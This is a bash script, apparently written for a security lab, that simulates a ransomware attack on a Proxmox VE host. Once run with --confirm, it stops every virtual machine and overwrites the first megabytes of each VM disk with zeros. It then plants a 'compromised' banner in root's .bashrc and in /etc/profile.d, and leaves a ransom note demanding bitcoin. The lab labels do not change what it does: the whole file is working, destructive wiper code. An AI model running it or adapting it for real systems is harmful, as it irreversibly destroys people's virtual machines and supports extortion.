#!/usr/bin/env bash
set -Eeuo pipefail

WIPE_MB="2"
BASHRC="${TARGET_BASHRC:-/root/.bashrc}"
PROFILE_D="/etc/profile.d/zzz-lab-ip-pwned.sh"
RANSOM_NOTE="/root/README_RESTORE_YOUR_FILES.txt"
CONTACT="evil@attacker.example"
LABEL="VICTIM-1"

red(){ printf '\033[1;31m%s\033[0m\n' "$*"; }
log(){ printf '\033[1;31m[attacker]\033[0m %s\n' "$*"; }
die(){ printf '%s\n' "$*" >&2; exit 1; }

[[ ${1:-} == --confirm ]] || die "Refusing to run without --confirm (this DESTROYS all VM disks on this node)."
[[ $EUID -eq 0 && -d /etc/pve ]] || die "Run as root on a Proxmox VE node."
command -v qm >/dev/null || die "qm not found — not a PVE node."

red "#  Running"

banner_body() {
cat <<BANNER
echo ''
echo '  ____  __        ___   _ _____ ____  '
echo ' |  _ \\ \\ \\      / / \\ | | ____|  _ \\ '
echo ' | |_) | \\ \\ /\\ / /|  \\| |  _| | | | |'
echo ' |  __/   \\ V  V / | |\\  | |___| |_| |'
echo ' |_|       \\_/\\_/  |_| \\_|_____|____/ '
echo ''
echo '  !! THIS PROXMOX NODE HAS BEEN COMPROMISED !!'
echo '  Every virtual machine disk on this host has been destroyed.'
echo '  Your guests will not boot. Do not bother troubleshooting.'
echo '  To recover, send 1 BTC and your ID ($LABEL) to $CONTACT'
echo '                       -- totally real ransomware --'
echo ''
BANNER
}

# === 1) stop every VM ====================================================
mapfile -t VMIDS < <(qm list 2>/dev/null | awk 'NR>1 {print $1}')
if ((${#VMIDS[@]} == 0)); then
    log "no VMs found on this node."
else
    log "stopping ${#VMIDS[@]} VM(s): ${VMIDS[*]}"
    for id in "${VMIDS[@]}"; do
        if [[ $(qm status "$id" 2>/dev/null) == *running* ]]; then
            log "  qm stop $id"
            qm stop "$id" --skiplock 1 >/dev/null 2>&1 || qm stop "$id" >/dev/null 2>&1 || true
        fi
    done
    # give QEMU a moment to release the disks
    sleep 3
fi

# === 2) find and wipe every VM disk ======================================
wiped=0
for id in "${VMIDS[@]}"; do
    while IFS= read -r line; do
        # line looks like:  scsi0: store:vmid/vm-...-disk-0.qcow2,size=442M
        case "$line" in *media=cdrom*) continue;; esac          # skip ISOs/CD
        val=${line#*: }                                          # strip "busN: "
        volid=${val%%,*}                                         # storage:volume
        [[ -n $volid && $volid != none ]] || continue
        path=$(pvesm path "$volid" 2>/dev/null) || continue
        if [[ ! -e $path ]]; then
            log "  (skip $volid — $path not present)"
            continue
        fi
        log "  wiping first ${WIPE_MB} MiB of VM $id disk: $path"
        dd if=/dev/zero of="$path" bs=1M count="$WIPE_MB" conv=notrunc status=none 2>/dev/null || \
            log "    !! could not write $path"
        wiped=$((wiped + 1))
    done < <(qm config "$id" 2>/dev/null | grep -E '^(scsi|sata|virtio|ide|efidisk|tpmstate)[0-9]+:')
done
sync
log "destroyed $wiped disk(s)."

# === 3) plant the attacker message =======================================
# (a) host root ~/.bashrc  — covers ssh / su / interactive non-login shells
{ printf '\n'; banner_body; printf '\n'; } >> "$BASHRC"
log "tampered with $BASHRC"

# (b) /etc/profile.d — guarantees it shows in the Proxmox dashboard shell
{ echo '#!/bin/sh'; banner_body; } > "$PROFILE_D"
chmod 0644 "$PROFILE_D"
log "planted $PROFILE_D"

# (c) ransom note
cat > "$RANSOM_NOTE" <<NOTE
YOUR VIRTUAL MACHINES HAVE BEEN DESTROYED.

All VM disks on node $(hostname -s) has been destroyed. Good luck recovering them. Make sure to contact us for further information.
NOTE
log "dropped $RANSOM_NOTE"

red "#  DONE."
